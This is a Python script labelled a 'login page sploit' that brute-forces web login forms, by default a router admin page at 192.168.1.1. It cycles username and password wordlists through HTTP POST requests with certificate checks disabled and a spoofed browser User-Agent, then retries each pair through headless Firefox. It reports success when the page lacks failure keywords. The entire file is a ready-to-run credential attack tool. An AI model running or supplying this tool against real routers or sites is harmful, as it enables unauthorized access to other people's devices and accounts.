# chmod +x /PATH-TO/selenium/webdriver/common/linux/selenium-manager

import requests
import sys
from selenium import webdriver
from selenium.webdriver.firefox.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC

# ANSI Colors
YELLOW = "\033[93m"
BLUE = "\033[94m"
GREEN = "\033[92m"
RED = "\033[91m"
RESET = "\033[0m"

lines = [
    "__        _______ ____",
    "\ \      / /  ___/ ___| YOUR",
    " \ \ /\ / /| |_  \___ \ LOGIN",
    "  \ V  V / |  _|  ___) |PAGE",
    "   \_/\_/  |_|   |____/ SPLOIT"
]

for line in lines:
    print(line)

def colored_print(text, color):
    return f"{color}{text}{RESET}"

def get_user_input(default, prompt, color):
    user_input = input(colored_print(prompt, color))
    if not user_input:
        return default
    return user_input

def is_read_only(element):
    return element.get_attribute("readonly") is not None

def wait_for_editable_input(driver, by, value):
    WebDriverWait(driver, 10).until(lambda d: not is_read_only(d.find_element(by, value)))

def brute_with_selenium(username, password, driver, url, expression):
    try:
        driver.get(url)

        username_input = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.NAME, "username"))
        )
        wait_for_editable_input(driver, By.NAME, "username")

        password_input = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.NAME, "password"))
        )
        wait_for_editable_input(driver, By.NAME, "password")

        username_input.clear()
        username_input.send_keys(username)
        password_input.clear()
        password_input.send_keys(password)
        password_input.submit()

        # Wait for page to load after submit
        import time
        time.sleep(3)

        driver_lower_content = driver.page_source.lower()

        if not any(item in driver_lower_content for item in expression):
            print("\nBrute Forcing...")
            print("[+] Username: ", username)
            print("[+] Password: ", password)
            print("Server Response:", driver.page_source[:500])
            return True
        return False
    except Exception as e:
        print(colored_print(f"Selenium error: {e}", RED))
        return False

def brute_with_requests(username, password, url, expression, session):
    try:
        response = session.post(url, data={'username': username, 'password': password}, verify=False, timeout=10)
        r_content = response.text.lower()
        if not any(item in r_content for item in expression):
            print("\nBrute Forcing...")
            print("[+] Username: ", username)
            print("[+] Password: ", password)
            print("Server Response:", response.text[:500])
            return True
        return False
    except requests.exceptions.SSLError as e:
        print(colored_print(f"SSL error: {e}", RED))
        return False
    except requests.exceptions.RequestException as e:
        print(colored_print(f"Request error: {e}", RED))
        return False

def main():
    usage = input(colored_print("Show URL usage? y/n: ", RESET))
    if usage.lower() == "y":
        print("Enter the login page URL, for example: https://site.com:1234/login-page/login.html ")
        print("- The file depends on how the login page was created, simply look at the login page URL and see if it has a file name. If not, just don't put anything after the URL.")
        print("- The port depends on whether the site supports HTTP or HTTPS. If it's on port 443, use HTTPS in the URL. If the site uses port 80, use HTTP in the URL. Or if the site has another service port, simply specify it in the URL.")
        print("URL format: http/https://<url>:<port>/<directory>/<login-file>")
    else:
        pass

    URL = get_user_input('http://192.168.1.1', "Router's ip (default: http://192.168.1.1) : ", RESET)
    print("\r")

    expression = {"failed", "error", "incorrect", "failure", "try", "again", "invalid", "upgrade", "outdated", "browser", "denied", "unauthorized"}

    # Setup requests session for connection reuse
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1',
    })

    # Setup Selenium driver (reused for all attempts)
    options = Options()
    options.headless = True
    driver = webdriver.Firefox(options=options)
    print(colored_print("\rFirefox WebDriver started successfully", YELLOW))

    combinations_tested = 0
    use_selenium = False

    while True:
        usernames_file = get_user_input("username.txt", "Usernames file location (default: username.txt): ", YELLOW)
        passwords_file = get_user_input("password.txt", "Passwords file location (default: password.txt): ", BLUE)

        try:
            with open(usernames_file, "r") as user_file:
                usernames = [u.strip() for u in user_file.readlines()]
            with open(passwords_file, "r") as pass_file:
                passwords = [p.strip() for p in pass_file.readlines()]
            break
        except FileNotFoundError:
            print("One or both files not found. Please provide valid file locations.")
        except PermissionError:
            print("Permission denied. Please check file permissions and try again.")
        except Exception as e:
            print(f"An error occurred while loading files: {e}")

    total_combinations = len(usernames) * len(passwords)

    try:
        for username in usernames:
            for password in passwords:
                combinations_tested += 1
                sys.stdout.write("\rCombinations tested: %d/%d" % (combinations_tested, total_combinations))
                sys.stdout.flush()

                # Try requests first (faster), fall back to Selenium if needed
                success = False
                if not use_selenium:
                    success = brute_with_requests(username, password, URL, expression, session)
                    if not success:
                        # Check if we should switch to Selenium (e.g., page requires JS)
                        # For now, continue with requests
                        pass

                if use_selenium or success is False:
                    # If requests failed or we're in Selenium mode, try Selenium
                    success = brute_with_selenium(username, password, driver, URL, expression)
                    if success:
                        sys.exit()
    except KeyboardInterrupt:
        print("\n\033[91mExiting...\033[0m")
    finally:
        driver.quit()
        session.close()

if __name__ == '__main__':
    requests.packages.urllib3.disable_warnings()
    main()
